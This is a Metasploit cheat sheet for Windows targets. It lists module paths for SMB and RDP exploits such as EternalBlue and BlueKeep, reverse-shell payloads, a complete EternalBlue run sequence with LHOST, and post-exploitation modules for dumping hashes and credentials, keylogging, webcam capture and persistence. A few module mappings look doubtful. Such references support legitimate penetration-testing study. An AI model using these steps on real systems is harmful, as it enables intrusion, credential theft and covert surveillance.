# Metasploit Cheat Sheet for Windows Targets

## Starting Metasploit
```bash
msfconsole          # Start Metasploit console
msfupdate           # Update Metasploit modules
```

---

## Basic Commands
| Action                  | Command                        |
|-------------------------|--------------------------------|
| Search module           | `search <keyword>`             |
| Use module              | `use <module_path>`            |
| Show options            | `show options`                 |
| Set option              | `set <OPTION> <value>`         |
| Run exploit             | `run` or `exploit`             |
| List sessions           | `sessions -l`                  |
| Interact with session   | `sessions -i <id>`             |

---

## Scanners (with Use Case)

| Name                              | Module Path                             | When/Why to Use                                      |
|------------------------------------|-----------------------------------------|------------------------------------------------------|
| SMB Version Scanner                | auxiliary/scanner/smb/smb_version       | Identify SMB version and detect vulnerable targets.  |
| SMB Login Brute Force              | auxiliary/scanner/smb/smb_login         | Brute-force SMB credentials to find valid logins.    |
| NetBIOS Name Service               | auxiliary/scanner/netbios/nbname        | Discover NetBIOS names and network devices.          |
| MSRPC Enumeration                  | auxiliary/scanner/dcerpc/endpoint_mapper| Enumerate MSRPC endpoints for lateral movement.      |
| SMB Share Enumeration              | auxiliary/scanner/smb/smb_enumshares    | Discover accessible SMB shares for file access.      |
| SMB Pipe Enumeration               | auxiliary/scanner/smb/smb_enumpipes     | Find named pipes used by services for further attack.|
| Port Scanner                       | auxiliary/scanner/portscan/tcp          | Scan for open TCP ports on the target host.          |
| Service Enumeration                | auxiliary/scanner/smb/smb_enumservices  | List Windows services for privilege escalation.      |
| Windows Enum Users                 | auxiliary/gather/windows_enum_users     | Enumerate local users for brute-force or escalation. |

---

## Exploits (with Use Case)

| Name                       | Module Path                                 | When/Why to Use                                        |
|----------------------------|---------------------------------------------|--------------------------------------------------------|
| EternalBlue (MS17-010)     | exploit/windows/smb/ms17_010_eternalblue    | Exploit vulnerable SMBv1; high-value remote code exec. |
| SMBGhost (CVE-2020-0796)   | exploit/windows/smb/smbghost                | Exploit modern SMBv3 servers for system shell access.  |
| MS08-067                   | exploit/windows/smb/ms08_067_netapi         | Target legacy Windows for remote code execution.       |
| PrintNightmare             | exploit/windows/printnightmare/cve_2021_34527| Abuse vulnerable Print Spooler for remote code exec.   |
| BlueKeep (RDP)             | exploit/windows/rdp/cve_2019_0708_bluekeep  | Remotely exploit RDP for code execution.               |
| Token Impersonation        | post/windows/manage/execute_powershell      | Run PowerShell as another user for privilege escalation.|
| Juicy Potato (Local PrivEsc)| exploit/windows/local/juicy_potato         | Escalate privileges locally via token abuse.           |

---

## Payloads (with Use Case)

| Name                      | Payload Path                                | When/Why to Use                                      |
|---------------------------|---------------------------------------------|------------------------------------------------------|
| Reverse TCP Meterpreter    | windows/meterpreter/reverse_tcp             | Get interactive remote shell over TCP.               |
| Reverse HTTPS Meterpreter  | windows/meterpreter/reverse_https           | Evade firewalls/proxies with encrypted comms.         |
| Bind TCP Meterpreter       | windows/meterpreter/bind_tcp                | Target listens for your connection; used in NAT.      |
| PowerShell Reverse TCP     | windows/powershell_reverse_tcp              | Execute shell via PowerShell, often AV evasion.       |
| Shell Reverse TCP          | windows/shell/reverse_tcp                   | Lightweight shell, use if Meterpreter is detected.    |
| VNC Inject                 | windows/vncinject/reverse_tcp               | Get remote desktop access for GUI interaction.        |

---

## Example: EternalBlue Exploit

```bash
use exploit/windows/smb/ms17_010_eternalblue
set RHOSTS <target_ip>
set LHOST <your_ip>
set PAYLOAD windows/meterpreter/reverse_tcp
set LPORT <your_port>
run
```

---

## Meterpreter Useful Commands

| Action                  | Command                        |
|-------------------------|--------------------------------|
| Background session      | `background`                   |
| Upload file             | `upload <local> <remote>`      |
| Download file           | `download <remote> <local>`    |
| Get system info         | `sysinfo`                      |
| Get user tokens         | `getuid`                       |
| List processes          | `ps`                           |
| Migrate process         | `migrate <pid>`                |
| Get webcam shot         | `webcam_snap`                  |

*(These are commands to run inside a Meterpreter shell after exploitation.)*

---

## Post-Exploitation Modules

| Name                           | Module Path                                 | When/Why to Use                                 |
|--------------------------------|---------------------------------------------|-------------------------------------------------|
| Hashdump (dump SAM hashes)     | post/windows/gather/hashdump                | Extract local password hashes for offline crack.|
| Mimikatz (dump creds)          | post/windows/gather/credentials/mimikatz    | Dump plaintext passwords and secrets.           |
| Screenshot                    | post/windows/manage/screen_capture          | Capture screen for surveillance or recon.       |
| Keylog                         | post/windows/capture/keylog_recorder        | Record keystrokes for further credential theft. |
| Persistence                    | post/windows/manage/persistence             | Maintain long-term access post-compromise.      |
| Enum Domain Accounts           | post/windows/gather/enum_domain_accounts    | List domain users for further targeting.        |
| Dump LSA Secrets               | post/windows/gather/lsa_secrets             | Extract sensitive secrets from Local Security Authority.|

---

## Tips

- Use `info <module>` for details on any module.
- Use `options` to see required settings.
- Always set `LHOST` (your IP) and `RHOSTS` (target IP).
- Use `exploit -j` to run as a job (background).
- Use `sessions -i <id>` to interact with a session.

---

## References

- [Metasploit Unleashed](https://www.offensive-security.com/metasploit-unleashed/)
- [Rapid7 Metasploit Docs](https://docs.rapid7.com/metasploit/)
- [Payload Reference](https://github.com/rapid7/metasploit-framework/wiki/Payloads)